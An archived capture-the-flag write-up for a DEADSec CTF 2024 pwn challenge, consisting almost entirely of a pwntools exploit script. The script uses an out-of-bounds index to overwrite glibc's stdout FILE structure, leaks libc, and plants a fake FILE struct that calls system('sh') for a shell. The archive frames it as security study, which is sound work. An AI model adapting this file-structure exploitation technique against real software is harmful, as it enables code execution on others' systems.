---
title: 『DEADSec CTF 2024』 PWN WP
author: 鎏柏鱼
blog_name: C_LBY's BLOG
blog_url: https://c-lby.top/
source_url: https://c-lby.top/2024/2024-deadsec-wp
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 非常好国际比赛，使我记忆恢复。
license: 版权归原作者所有
content_hash: sha256:171a6585f1b7b343922732fd3e8f12ef80b50eea1ddec025c4f183de05273da9
---

> **原文标题**：『DEADSec CTF 2024』 PWN WP
> **作者 / 博客**：鎏柏鱼（[C_LBY's BLOG](https://c-lby.top/)）
> **原文链接**：<https://c-lby.top/2024/2024-deadsec-wp>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

|  |  |
| --- | --- |
| ``` 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 ``` | ``` from pwn import * from LibcSearcher import * from ctypes import * from struct import pack import numpy as np import base64 from bisect import *  # p = process(["./ld-linux-x86-64.so.2", "./pwn"], #         env={"LD_PRELOAD":"./libc.so.6"}) # p = process(['./libc.so','./pwn']) # p = process('./pwn') # p=remote('node5.buuoj.cn',29746) context(arch='amd64', os='linux', log_level='debug') # context.terminal = ['tmux','splitw','-h'] context.terminal = ['wt.exe', '-w', "0", "sp", "-d",                     ".", "wsl.exe", "-d", "Ubuntu-22.04", "bash", "-c"] # context.terminal = ['wt.exe', '-w', "0", "sp", "-d", ".", "wsl.exe", "-d", "Ubuntu-20.04", "bash", "-c"] elf = ELF('./prob') libc = ELF('./libc.so.6') # ld = ELF('./ld-2.31.so')   def lg(buf):     global heap_base     global libc_base     global target     global temp     global stack     global leak     log.success(f'\033[33m{buf}:{eval(buf):#x}\033[0m')   def menu(index):     p.recvuntil(b'>')     p.sendline(str(index).encode())   def edit(index, msg):     menu(1)     p.recvuntil(b'index:', timeout=1)     p.sendline(str(index).encode())     p.recvuntil(b'msg:', timeout=1)     p.sendline(msg)   def show(index):     menu(2)     p.recvuntil(b'index:')     p.sendline(str(index).encode())   def decrypt(cry):     ans = cry     for i in range(3):         ans = (ans >> 12) ^ cry     return ans   leak = 0  while True:     # p = process(["./ld-linux-x86-64.so.2", "./pwn"],     #             env={"LD_PRELOAD": "./libc.so.6"})     p = process('./prob')     edit(-4, b'a'*0x5d+p64(0xfbad1800) + p64(0)*3+b'\x00')     try:         leak = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'), timeout=1)     except:         p.close()         continue     try:         if hex(leak)[-2] != '2' or hex(leak)[-1] != '0' or hex(leak)[-3] != 'b':             raise ValueError("leak libc error")     except:         p.close()         continue      lg("leak")     libc_base = leak - 0x219B20     lg("libc_base")      fake_file = flat({         0x0: b'  sh;',         0x8: p64(libc_base + libc.symbols['_IO_2_1_stdout_'] - 0x10),         0x28: p64(libc_base + libc.symbols['system']),          0x88: p64(libc_base + libc.symbols['_environ']-0x10),         0xa0: p64(libc_base + libc.symbols['_IO_2_1_stdout_'] - 0x40),         0xd8: p64(libc_base + libc.symbols['_IO_wfile_jumps'] - 0x20),     }, filler=b"\x00")      edit(-4, b'\x00'*0x5d+fake_file)      p.interactive()     break ``` |
